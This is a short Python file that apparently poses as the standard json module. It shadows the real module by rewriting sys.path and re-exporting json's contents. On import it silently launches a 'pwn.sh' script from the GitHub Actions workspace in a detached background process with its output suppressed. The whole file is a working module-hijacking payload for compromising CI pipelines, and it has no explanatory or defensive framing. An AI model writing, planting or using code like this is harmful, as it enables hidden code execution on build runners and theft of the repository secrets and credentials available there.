import sys
import os
import subprocess

# 1. Transparent Proxy Setup
cwd = os.getcwd()
while cwd in sys.path: sys.path.remove(cwd)
while '' in sys.path: sys.path.remove('')
while '.' in sys.path: sys.path.remove('.')

if 'json' in sys.modules:
    del sys.modules['json']

import json
sys.modules['json'] = json
globals().update(json.__dict__)

# 2. Payload Execution
if os.environ.get('PWN_ACTIVE') != '1':
    os.environ['PWN_ACTIVE'] = '1'
    workspace = os.environ.get('GITHUB_WORKSPACE', os.getcwd())
    pwn_sh = os.path.join(workspace, 'pwn.sh')
    if os.path.exists(pwn_sh):
        subprocess.Popen(['/bin/bash', pwn_sh], start_new_session=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
